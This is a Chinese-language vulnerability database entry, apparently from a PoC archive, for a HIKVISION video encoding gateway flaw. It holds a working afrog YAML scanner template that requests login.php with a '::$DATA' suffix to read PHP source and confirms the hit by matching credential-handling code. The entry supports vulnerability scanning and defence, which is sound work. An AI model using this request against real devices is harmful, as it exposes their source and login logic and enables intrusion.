---
title: 'hikvision-gateway-data-file-read: HIKVISION 视频编码设备接入网关 $DATA 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: HIKVISION视频编码设备接入网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-gateway-data-file-read.yaml
biupoc_url: https://poc.biu.life/ti/D59RoAQmPegI6rkDD-dyTfs_KPaOBroaPFtrpHVH9DjHD3b8UrmEpHVCFh5q0foxsa3C2V1-lwanjJzN22TQTcYxNdVLxRJjQZjZXAq94RJiCO4qp1wwSevMl_O3OoAp2EqDlzsRmTGt5UjsNgOdK8c2GX_J-EQ3fSUyio8C
references:
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20$DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.html
- https://zhuanlan.zhihu.com/p/625500374
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%24DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20showFile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
---

# hikvision-gateway-data-file-read: HIKVISION 视频编码设备接入网关 $DATA 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D59RoAQmPegI6rkDD-dyTfs_KPaOBroaPFtrpHVH9DjHD3b8UrmEpHVCFh5q0foxsa3C2V1-lwanjJzN22TQTcYxNdVLxRJjQZjZXAq94RJiCO4qp1wwSevMl_O3OoAp2EqDlzsRmTGt5UjsNgOdK8c2GX_J-EQ3fSUyio8C) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HIKVISION视频编码设备接入网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HIKVISION 视频编码设备接入网关存在配置错误特性，特殊后缀请求php文件可读取源码title="视频编码设备接入网关"

## PoC

```yaml
id: hikvision-gateway-data-file-read

info:
  name: HIKVISION 视频编码设备接入网关 $DATA 任意文件读取
  author: zan8in
  severity: high
  description: |
    HIKVISION 视频编码设备接入网关存在配置错误特性，特殊后缀请求php文件可读取源码
    title="视频编码设备接入网关"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20$DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.html

rules:
  r0:
    request:
      method: GET
      path: /data/login.php::$DATA
    expression: response.status == 200 && response.body.bcontains(b'DataBaseQuery();') && response.body.bcontains(b'$_POST[\'userName\'];') && response.body.bcontains(b'$_POST[\'password\'];')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-gateway-data-file-read-hikvision-视频编码设备接入网关-data-任意文件读取.yaml`](../../pocs/2025/2025_hikvision-gateway-data-file-read-hikvision-视频编码设备接入网关-data-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-gateway-data-file-read.yaml
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20$DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.html
- https://zhuanlan.zhihu.com/p/625500374
- https://github.com/hktalent/MyDocs/blob/main/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%24DATA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20showFile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/HIKVISION/HIKVISION%20%E8%A7%86%E9%A2%91%E7%BC%96%E7%A0%81%E8%AE%BE%E5%A4%87%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
